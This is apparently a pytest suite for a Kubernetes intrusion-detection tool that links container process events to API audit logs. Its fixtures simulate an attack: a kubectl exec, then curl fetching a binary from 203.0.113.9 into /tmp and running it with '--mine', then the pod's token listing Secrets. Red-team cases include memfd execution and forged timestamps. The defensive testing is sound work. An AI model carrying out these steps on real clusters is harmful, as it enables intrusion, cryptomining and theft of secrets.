"""`posture lookout` (G703) and `posture investigate` (G704): two logs, one incident."""

from __future__ import annotations

import json
import os
import signal
import subprocess
import sys
import threading
import time
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

import pytest
import yaml

from kube_noob import cli, lookout

Obj = dict[str, Any]
T0 = datetime(2026, 12, 31, 12, 0, 0, tzinfo=UTC)
POD = "web-7d9f8b6c5d-x1abc"


def z(seconds: float) -> str:
    return (T0 + timedelta(seconds=seconds)).strftime("%Y-%m-%dT%H:%M:%S.%f000Z")


def process(
    number: str, binary: str, args: str, at: float, parent: str, pod: str | None = POD, born: float = -3600
) -> Obj:
    p: Obj = {"exec_id": number, "pid": 1, "uid": 0, "cwd": "/", "binary": binary, "arguments": args,
              "flags": "execve clone", "start_time": z(at), "parent_exec_id": parent}  # fmt: skip
    if pod:
        box = {
            "id": "containerd://" + "ab" * 32,
            "name": "web",
            "start_time": z(born),
            "image": {"id": "x", "name": "y"},
        }
        p |= {"docker": "ab" * 15 + "a", "pod": {"namespace": "shop", "name": pod, "container": box, "workload": "web",
                                                "workload_kind": "Deployment"}}  # fmt: skip
    return p


HOST = process("runc", "/usr/bin/containerd-shim-runc-v2", "-namespace k8s.io", -3600, "", None)
MAIN = process("main", "/usr/sbin/nginx", "-g daemon off;", -3600, "runc")


def started(number: str, binary: str, args: str, at: float, above: Obj, **more: Any) -> str:
    event = {"process": process(number, binary, args, at, above["exec_id"], **more), "parent": above}
    return json.dumps({"process_exec": event, "node_name": "node-1", "time": z(at)})


def request(verb: str, resource: str, name: str, at: float, *, sub: str = "", user: Obj | None = None, code: int = 200,
            namespace: str = "shop", uri: str = "", **more: Any) -> str:  # fmt: skip
    ref = {"resource": resource, "namespace": namespace, "name": name, "apiVersion": "v1"}
    return json.dumps(
        {
            "kind": "Event", "apiVersion": "audit.k8s.io/v1", "level": "Metadata", "auditID": f"id-{at}-{verb}",
            "stage": "ResponseComplete", "requestURI": uri or f"/api/v1/namespaces/{namespace}/{resource}/{name}",
            "verb": verb, "user": user or {"username": "mallory", "groups": ["system:authenticated"]},
            "sourceIPs": ["198.51.100.7"], "objectRef": {**ref, **({"subresource": sub} if sub else {})},
            "responseStatus": {"code": code}, "requestReceivedTimestamp": z(at), "stageTimestamp": z(at + 0.01), **more,
        }
    )  # fmt: skip


TOKEN = {
    "username": "system:serviceaccount:shop:web",
    "groups": ["system:serviceaccounts", "system:authenticated"],
    "extra": {"authentication.kubernetes.io/pod-name": [POD]},
}
#: Somebody goes into the pod with kubectl exec, fetches a tool, and reads the Secrets with the pod's token.
SHELL = process("shell", "/bin/bash", "", 60, "runc")
EVENTS = [
    started("main", "/usr/sbin/nginx", "-g daemon off;", -3600, HOST),
    started("shell", "/bin/bash", "", 60, HOST),
    started("get", "/usr/bin/curl", "http://203.0.113.9/x -o /tmp/x", 65, SHELL),
    started("x", "/tmp/x", "--mine", 70, SHELL),
]
LOG = [
    request(
        "create",
        "pods",
        POD,
        59.5,
        sub="exec",
        uri=f"/api/v1/namespaces/shop/pods/{POD}/exec?command=bash&container=web",
    ),
    request("list", "secrets", "", 80, user=TOKEN, uri="/api/v1/namespaces/shop/secrets"),
    request("get", "pods", "other", 90, user={"username": "alice", "groups": ["system:authenticated"]}),
]


def files(at: Path, events: list[str] | None, log: list[str] | None) -> list[str]:
    out = []
    for flag, name, lines in (("--events", "e.log", events), ("--audit-log", "a.log", log)):
        if lines is not None:
            (at / name).write_text("".join(x + "\n" for x in lines))
            out += [flag, str(at / name)]
    return out


def ask(capsys: pytest.CaptureFixture[str], *argv: str) -> tuple[int, Obj]:
    code = cli.main(["posture", "investigate", *argv, "--format", "json"])
    return code, json.loads(capsys.readouterr().out)


def test_two_logs_are_one_incident_with_who_and_what(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    code, r = ask(capsys, *files(tmp_path, EVENTS, LOG), "--keep", str(tmp_path / "kept"))
    (i,) = r["incidents"]
    assert code == 1 and (i["namespace"], i["pod"], i["workload"], i["node"]) == ("shop", POD, "web", "node-1")
    assert i["level"] in ("high", "critical")
    (who,) = i["entered"]
    assert (who["user"], who["from"], who["how"], who["sure"]) == ("mallory", "198.51.100.7", "exec", True)
    steps = [(s["of"], s["what"].split(" ")[0]) for s in i["timeline"]]
    assert steps == [("request", "create"), ("process", "/bin/bash"), ("process", "/usr/bin/curl"), ("process", "/tmp/x"),  # noqa: E501
                     ("request", "list")]  # fmt: skip
    assert i["timeline"][-1]["with"] == "the pod's own token"
    assert {s["kind"] for s in i["signals"]} >= {"entered", "writable", "request"}
    assert i["open"] == [lookout.QUESTIONS["network"], lookout.QUESTIONS["files"]]
    kept = tmp_path / "kept" / f"{i['id']}.jsonl"
    rows = [json.loads(x) for x in kept.read_text().splitlines()]
    assert [r["line"] for r in rows[:-1]] == [LOG[0], *EVENTS[1:], LOG[1]] and rows[-1]["sum"] == i["evidence"]["sum"]
    assert cli.main(["posture", "investigate", "--verify", str(kept)]) == 0
    capsys.readouterr()
    changes: list[Any] = [lambda x: x[1:], lambda x: x[:-1], lambda x: x[:2], lambda x: [*x[:1], *x[2:]]]
    for change in [*changes, lambda x: [x[0].replace("mallory", "alice"), *x[1:]]]:
        kept.write_text("\n".join(change([json.dumps(r) for r in rows])))
        assert cli.main(["posture", "investigate", "--verify", str(kept)]) == 1
        capsys.readouterr()


def test_what_one_log_alone_cannot_say_is_asked(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    code, r = ask(capsys, *files(tmp_path, EVENTS, None))
    assert code == 1 and r["incidents"][0]["entered"] == []
    assert {lookout.QUESTIONS["in"], lookout.QUESTIONS["audit"]} <= set(r["incidents"][0]["open"])


def test_two_requests_that_fit_are_both_named(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    other = request("create", "pods", POD, 58, sub="exec", user={"username": "alice", "groups": []})
    _, r = ask(capsys, *files(tmp_path, EVENTS, [other, *LOG]))
    (who,) = r["incidents"][0]["entered"]
    assert who["user"] == "alice or mallory" and who["sure"] is False


def test_an_ordinary_day_is_no_incident(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    """The container's first program, a worker of it, a refused exec and somebody who looks at pods."""
    events = [EVENTS[0], *(started(f"w{i}", "/usr/sbin/nginx", "worker", i, MAIN) for i in (5, 100))]
    log = [LOG[2], request("create", "pods", POD, 20, sub="exec", code=403)]
    code, r = ask(capsys, *files(tmp_path, events, log), "--no-policies")
    assert (code, r["incidents"], r["notDetermined"]) == (0, [], [])


@pytest.mark.parametrize(
    ("events", "log", "said"),
    [
        ([json.dumps({"rate_limit_info": {"number_of_dropped_process_events": "7"}, "node_name": "n", "time": z(1)}),
          EVENTS[0]], None, "7 process event(s)"),
        (["{broken", EVENTS[0]], None, "could not be read"),
        ([], None, "no program in a pod"),
        ([EVENTS[0]], [], "no request"),
        ([EVENTS[0]], [LOG[2]], "different times"),
    ],
)  # fmt: skip
def test_a_log_with_a_hole_is_no_quiet_night(
    events: list[str], log: list[str] | None, said: str, tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    code, r = ask(capsys, *files(tmp_path, events, log))
    assert code == 5 and said in " ".join(r["notDetermined"])


def test_what_never_ran_before_is_told_with_an_earlier_export(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    (tmp_path / "before.log").write_text("\n".join([EVENTS[0], started("d", "/usr/bin/date", "", 1, MAIN)]))
    events = [started("d2", "/usr/bin/date", "", 10, MAIN), started("w", "/usr/bin/whoami", "", 11, MAIN)]
    code, r = ask(capsys, *files(tmp_path, events, None), "--no-policies", "--learned", str(tmp_path / "before.log"))
    assert code == 1 and [s["what"] for s in r["incidents"][0]["signals"]] == [
        "/usr/bin/whoami never ran in this container before"
    ]
    assert ask(capsys, *files(tmp_path, events, None), "--no-policies")[0] == 0


# -- while it goes on --------------------------------------------------------------------------------------------------


def told(engine_args: Obj, lines: list[tuple[str, str]]) -> list[Obj]:
    from kube_noob import detections
    from kube_noob.yamlio import load_documents

    out: list[Obj] = []
    rules = detections.rules([("r", load_documents(detections.own_rules()))], detections._Names({}))[0]
    e = lookout.Engine(out.append, rules=rules, **engine_args)
    for kind, line in lines:
        (e.process_line if kind == "e" else e.audit_line)(line)
    e.end()
    return out


def test_an_incident_is_told_once_and_then_only_when_it_gets_worse() -> None:
    many = [("e", started(f"n{i}", "/usr/bin/id", "", 61 + i, SHELL)) for i in range(50)]
    out = told({}, [("e", EVENTS[0]), ("e", EVENTS[1]), *many, ("e", EVENTS[3])])
    assert [x["kind"] for x in out] == ["incident", "worse", "closed"]
    assert out[-1]["steps"] == 52 and out[-1]["untold"] == 50


def test_the_api_servers_log_can_come_later() -> None:
    """It is written in batches, so the program is there before the request that started it."""
    out = told({}, [("e", EVENTS[1]), ("a", LOG[0])])
    assert [x["kind"] for x in out] == ["incident", "who", "closed"] and out[0]["cameIn"] is None
    assert out[1]["cameIn"]["user"] == "mallory"


def test_a_server_that_starts_a_shell() -> None:
    shell = started("s", "/bin/sh", "-c id", 5, MAIN)
    out = told({"least": "medium"}, [("e", EVENTS[0]), ("e", shell)])
    assert out[0]["level"] == "medium" and out[0]["signals"] == ["nginx started sh"]
    late = lookout.Usual(timedelta(0), {"shop/web/web": {"from": z(-9000), "programs": {"/usr/sbin/nginx": 1}}})
    assert told({"usual": late}, [("e", EVENTS[0]), ("e", shell)])[0]["level"] == "high"
    late.held["shop/web/web"]["programs"]["/bin/sh"] = 1
    assert told({"usual": late, "least": "medium"}, [("e", EVENTS[0]), ("e", shell)]) == []


def test_what_an_intruder_starts_is_not_learned(tmp_path: Path) -> None:
    usual = lookout.Usual(timedelta(hours=24))
    told({"usual": usual}, [("e", x) for x in EVENTS])
    (one,) = usual.held.values()
    assert list(one["programs"]) == ["/usr/sbin/nginx"]
    usual.save(tmp_path / "s.json", T0)
    again = lookout.Usual.open(tmp_path / "s.json", timedelta(hours=1))
    assert again.last == T0 and again.ask("shop/web/web", "/usr/bin/id", T0 + timedelta(hours=2)) == "new"
    (tmp_path / "s.json").write_text("{}")
    with pytest.raises(lookout.WatchError):
        lookout.Usual.open(tmp_path / "s.json", timedelta(hours=1))


def test_it_runs_beside_a_log_that_grows(tmp_path: Path) -> None:
    """The command itself, on files that are written while it reads, with a restart in between."""
    env = {**os.environ, "PYTHONPATH": str(Path(__file__).resolve().parents[1] / "src")}
    given = files(tmp_path, [EVENTS[0]], [])
    argv = [sys.executable, "-m", "kube_noob", "posture", "lookout", *given, "--state", str(tmp_path / "s.json"),
            "--keep", str(tmp_path / "kept"), "--format", "json"]  # fmt: skip

    def once(write: list[tuple[str, str]], until: str) -> tuple[int, list[Obj]]:
        p = subprocess.Popen(argv, stdout=subprocess.PIPE, text=True, env=env)
        assert p.stdout is not None
        threading.Timer(60, p.kill).start()
        out = [json.loads(p.stdout.readline())]
        for name, line in write:
            with (tmp_path / name).open("a") as f:
                f.write(line + "\n")
        for text in p.stdout:
            out.append(json.loads(text))
            if out[-1]["kind"] == until:
                break
        time.sleep(0.2)
        p.send_signal(signal.SIGTERM)
        out += [json.loads(x) for x in p.stdout]
        return p.wait(), out

    code, out = once([("a.log", LOG[0]), *(("e.log", x) for x in EVENTS[1:])], "incident")
    kinds = [x["kind"] for x in out]
    assert code == 1 and kinds[0] == "begin" and kinds[-1] == "end", out
    assert len(list((tmp_path / "kept").iterdir())) == 1
    code, out = once([("e.log", "{broken")], "away")
    assert code == 5 and out[1]["kind"] == "away", "what was written while nobody looked is told"


def test_what_runs_it_can_reach_nothing(capsys: pytest.CaptureFixture[str]) -> None:
    argv = [
        "posture",
        "lookout",
        "--events",
        "/var/run/cilium/tetragon/tetragon.log",
        "--audit-log",
        "/var/log/a/audit.log",
    ]
    assert cli.main([*argv, "--manifest"]) == 0
    docs = list(yaml.safe_load_all(capsys.readouterr().out))
    assert [d["kind"] for d in docs] == ["Namespace", "NetworkPolicy", "DaemonSet", "DaemonSet"]
    assert docs[1]["spec"]["policyTypes"] == ["Ingress", "Egress"] and "egress" not in docs[1]["spec"]
    for d in docs[2:]:
        spec = d["spec"]["template"]["spec"]
        (box,) = spec["containers"]
        assert spec["automountServiceAccountToken"] is False and box["securityContext"]["capabilities"] == {
            "drop": ["ALL"]
        }
        assert next(m for m in box["volumeMounts"] if m["name"] == "log")["readOnly"] is True


# -- what a red team found ---------------------------------------------------------------------------------------------


def known(**more: Any) -> lookout.Usual:
    """A workload that has been learned."""
    held = {"shop/web/web": {"from": z(-90_000), "programs": {"/usr/sbin/nginx": 1}}, **more}
    return lookout.Usual(timedelta(hours=1), held)


def test_a_program_without_a_file_is_not_taken_for_the_engine() -> None:
    body = json.loads(started("m", "/proc/self/fd/3", "--mine", 5, MAIN))
    body["process_exec"]["process"]["binary_properties"] = {"file": {"path": "memfd:x"}}
    child = started("c", "/usr/bin/id", "", 6, body["process_exec"]["process"])
    forward = request("create", "pods", POD, 4, sub="portforward", user={"username": "alice"})
    out = told({}, [("e", EVENTS[0]), ("a", forward), ("e", json.dumps(body)), ("e", child)])
    assert out[0]["level"] == "critical" and out[-1]["cameIn"] is None
    assert not [x for x in out if "from outside" in " ".join(x.get("signals", []))]
    init = started("i", "/proc/self/fd/6", "init", 60, HOST)
    assert told({"least": "medium", "usual": known()}, [("e", EVENTS[0]), ("e", init)]) == []


def test_only_an_exec_lets_somebody_in() -> None:
    for sub in ("portforward", "attach", "proxy"):
        near = request("create", "pods", POD, 59, sub=sub, user={"username": "alice"})
        out = told({"least": "medium"}, [("e", EVENTS[0]), ("a", near), ("e", EVENTS[1])])
        assert out[-1]["cameIn"] is None, sub


def test_a_debugging_container_is_told_and_not_learned() -> None:
    usual = known()
    shell = json.loads(started("d", "/bin/sh", "", 5, HOST))
    shell["process_exec"]["process"]["pod"]["container"] |= {"name": "debugger-x", "start_time": z(5)}
    asked = request("patch", "pods", POD, 3, sub="ephemeralcontainers")
    out = told({"usual": usual, "least": "medium"}, [("e", EVENTS[0]), ("a", asked), ("e", json.dumps(shell))])
    alone = told({"usual": known(), "least": "medium"}, [("e", EVENTS[0]), ("e", json.dumps(shell))])
    assert "debugger-x is a container that this workload had not" in alone[0]["signals"]
    assert out[-1]["cameIn"]["user"] == "mallory" and usual.held["shop/web/debugger-x"]["programs"] == {}


def test_a_path_that_the_sensor_did_not_keep_is_told() -> None:
    body = json.loads(started("l", "/x" * 120, "", 5, MAIN))
    body["process_exec"]["process"]["flags"] = "execve truncFilename"
    out = told({"usual": known(), "least": "medium"}, [("e", EVENTS[0]), ("e", json.dumps(body))])
    assert "is not known" in out[0]["signals"][0]


def test_a_time_that_a_client_wrote_does_not_move_a_request(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    made = json.loads(request("create", "pods", "evil", 85, user=TOKEN, code=201))
    lie = {"requestObject": {"metadata": {"annotations": {"requestReceivedTimestamp": "2026-12-31T00:00:00Z"}}}}
    log = [*LOG[:2], json.dumps({**lie, **made})]
    _, r = ask(capsys, *files(tmp_path, EVENTS, log), "--after", "2026-12-31T11:00:00Z")
    assert r["incidents"][0]["timeline"][-1]["what"] == "create pods shop/evil"
    assert "the pod's own token was used to start something" in [s["what"] for s in r["incidents"][0]["signals"]]


def test_noise_does_not_push_out_what_counts(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    noise = [started(f"n{i}", "/bin/true", "", 61 + i / 10_000, SHELL) for i in range(4_500)]
    events = [*EVENTS[:2], *noise, *EVENTS[2:]]
    _, r = ask(capsys, *files(tmp_path, events, LOG), "--keep", str(tmp_path / "kept"), "--no-policies")
    (i,) = r["incidents"]
    steps = [s["what"] for s in i["timeline"]]
    assert "/tmp/x --mine" in steps and steps[-1] == "list secrets shop" and i["more"] > 0
    assert i["evidence"]["leftOut"] == i["more"] and lookout.verify(tmp_path / "kept" / f"{i['id']}.jsonl")[1] == ""


def test_the_audit_log_alone_tells_of_a_token_that_does_what_it_never_did() -> None:
    held = {"token of shop/web": {"from": z(-90_000), "programs": {"go into a pod": 1}}}
    out = told({"usual": known(**held)}, [("a", LOG[1])])
    assert out[0]["level"] == "high" and "read Secrets" in out[0]["signals"][0]
    held["token of shop/web"]["programs"]["read Secrets"] = 1  # type: ignore[index]
    assert told({"usual": known(**held)}, [("a", LOG[1])]) == []


def test_a_shell_of_a_server_is_not_learned_but_can_be_accepted() -> None:
    usual = lookout.Usual(timedelta(hours=24))
    shell = [("e", EVENTS[0]), ("e", started("s", "/bin/sh", "-c id", 5, MAIN))]
    told({"usual": usual}, shell)
    assert "/bin/sh" not in usual.held["shop/web/web"]["programs"]
    usual.accept("shop/web/web=/bin/sh")
    assert told({"usual": usual, "least": "medium"}, shell) == []
    with pytest.raises(lookout.WatchError):
        usual.accept("web=/bin/sh")


def test_what_is_remembered_has_an_end_and_a_time_to_come_changes_nothing() -> None:
    e = lookout.Engine(lambda _: None)
    for i in range(500):
        e.audit_line(request("get", "pods", f"p{i}", i * 30, sub="proxy"))
    assert len(e.asked) < 100
    e.audit_line(request("get", "pods", "x", 3_000_000_000))
    assert e.now < T0 + timedelta(days=1) and e.unread == 1
